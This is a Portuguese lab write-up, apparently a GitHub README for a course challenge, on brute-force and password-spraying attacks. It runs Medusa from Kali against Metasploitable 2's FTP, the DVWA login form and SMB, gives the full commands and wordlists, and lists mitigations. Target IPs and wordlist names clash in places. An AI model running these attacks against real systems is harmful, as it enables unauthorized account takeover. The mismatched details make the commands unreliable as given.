# Bruteforce-kali-medusa-dio

Auditoria de Força Bruta com Kali Linux e Medusa
Kali Linux Medusa Metasploitable

* Descrição do Projeto
Este projeto demonstra, em ambiente controlado, ataques de força bruta e password spraying utilizando Kali Linux e a ferramenta Medusa contra o Metasploitable 2 (VM vulnerável). 

Foram simulados três cenários reais de auditoria de segurança:

- FTP Brute Force - Ataque direto ao serviço FTP
- Web Form Brute Force - Ataque ao DVWA (Damn Vulnerable Web Application)
- SMB Password Spraying - Tentativa de autenticação com senhas comuns em múltiplos usuários

* Objetivos de Aprendizagem
 Compreender ataques de força bruta em diferentes serviços
 Utilizar Kali Linux e Medusa para auditoria de segurança
 Documentar processos técnicos de forma estruturada
 Reconhecer vulnerabilidades e propor mitigações
 Criar portfólio técnico no GitHub
 
* Configuração do Laboratório
Ambiente Virtualizado
Componente	Especificação
Hypervisor	Oracle VirtualBox 7.x
Rede	Host-Only (192.168.0.0/24)
Kali Linux	2024.x (Atacante) - IP: 192.168.0.18
Metasploitable 2	Vulnerável (Alvo) - IP: 192.168.0.19
Configuração de Rede
# Verificar conectividade
ping -c 4 192.168.0.19

# Escanear portas abertas
nmap -sV -p- 192.168.0.21

-Ferramentas Utilizadas
Medusa - Ataque de força bruta paralelizado

Nmap - Descoberta de serviços

Enum4linux - Enumeração SMB

Hydra (opcional) - Alternativa para testes

Wordlists - JRkali, customizadas

Simulação de ataque

1 - FTP Brute Force
Descoberta do serviço
bash
nmap -p21 -sV 192.168.0.21
Wordlist customizada
cat wordlists/ftp_passwords.txt


* Ataque com Medusa

medusa -h 192.168.0.19 -u msfadmin -P wordlists/ftp_passwords.txt -M ftp -t 4
Resultado Esperado

ACCOUNT FOUND: [ftp] Host: 192.168.0.21 User: msfadmin Password: msfadmin [SUCCESS]
Validação do acesso

ftp 192.168.0.21
# Usuário: msfadmin
# Senha: msfadmin
https://images/medusa-ftp-success.png

2 - Web Form Brute Force (DVWA)
Acesso ao DVWA
URL: http://192.168.0.19/dvwa/login.php
Login padrão: admin / password
Análise do formulário
# Identificar parâmetros do formulário
curl -s http://192.168.0.21/dvwa/login.php | grep -i "form\|input"
Preparar wordlist

# Extrair 100 senhas do JRkali
zcat /usr/share/wordlists/rockyou.txt.gz | head -100 > wordlists/JRkali.txt
Ataque com Medusa (HTTP FORM)

medusa -h 192.168.0.21 -u admin -P wordlists/rockyou_100.txt \
  -M http -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -t 4
Resultado
ACCOUNT FOUND: [http] Host: 192.168.0.19 User: admin Password: password [SUCCESS]
https://images/medusa-dvwa.png

3 - MB Password Spraying
Enumeração de usuários SMB
enum4linux -a 192.168.0.21 | tee docs/enum4linux_output.txt

# Extrair usuários válidos
cat docs/enum4linux_output.txt | grep "user:" | awk '{print $2}' > wordlists/smb_users.txt
echo "administrator" >> wordlists/smb_users.txt
echo "guest" >> wordlists/smb_users.txt
Wordlist para password spraying
cat << 'EOL' > wordlists/senhas_pray.txt
msfadmin
password
123456
admin
root
toor
EOL
Ataque com Medusa (SMB)
medusa -h 192.168.0.21 -U wordlists/smb_users.txt -P wordlists/senhas_pray.txt \
  -M smbnt -t 2 -T 5
Validação do acesso SMB
# Listar compartilhamentos
smbclient -L //192.168.0.21 -U msfadmin

# Conectar ao compartilhamento
smbclient //192.168.0.21/tmp -U msfadmin
https://images/medusa-smb.png
https://images/smbclient-access.png

Métodos de Mitigação
Para FTP
- Desabilitar autenticação anônima
- Implementar fail2ban para bloqueio automático
- Usar chaves SSH em vez de senhas
- Monitorar logs de autenticação

Para Web Applications
- Implementar CAPTCHA após 3 tentativas falhas
- Rate limiting por IP
- Autenticação multifator (MFA)
- Bloqueio temporário de conta

Para SMB/Active Directory
- Política de senhas fortes (complexidade + comprimento)
- Account lockout policy (ex: 5 tentativas, bloqueio 15min)
- Monitorar eventos 4625 (falhas de logon)
- Desabilitar SMBv1 e usar SMBv3 com assinatura

* Conclusão e Aprendizados
Métricas de Sucesso
Cenário	Tempo médio	Taxa de sucesso
FTP	2-5 segundos	100% (com wordlist correta)
DVWA	10-30 segundos	100% (senha padrão)
SMB	5-10 segundos	100% (credenciais conhecidas)
Principais Aprendizados
Wordlists realistas são cruciais para eficácia do ataque

Password spraying é mais furtivo que brute force tradicional

Enumeração prévia (enum4linux, nmap) aumenta significativamente as chances

Paralelismo (-t, -T no Medusa) afeta performance e detecção

Ambientes mal configurados são extremamente vulneráveis

Estruturação  do Repositório
brute-force-audit-kali-medusa/
├── README.md                 # Documentação principal
├── images/                   # Evidências screenshots
│   ├── lab-network.png
│   ├── nmap-scan.png
│   ├── medusa-ftp-success.png
│   ├── medusa-dvwa.png
│   ├── medusa-smb.png
│   └── smbclient-access.png
├── wordlists/               # Wordlists utilizadas
│   ├── ftp_passwords.txt
│   ├── smb_users.txt
│   ├── senhas_pray.txt
│   └── JRkali.txt
├── scripts/                 # Scripts de automação
│   └── generate-wordlists.sh
└── docs/                    # Documentação adicional
    ├── enum4linux_output.txt
    └── mitigation-checklist.md
Referências
Kali Linux Official

Medusa Documentation

Metasploitable 2

OWASP Brute Force Attacks

Observações:
Este projeto foi desenvolvido exclusivamente para fins educacionais em ambiente controlado. Os ataques foram realizados contra uma VM propositalmente vulnerável (Metasploitable 2). Não utilize estas técnicas em sistemas sem autorização explícita.

Autor
Nome: [Seu Nome]

GitHub: [Seu Usuário]

Desafio: DIO - Pentest com Kali Linux e Medusa

Status do Projeto: Concluído
Data da Entrega: Dezembro/2026
Nota: Atende todos os requisitos do desafio
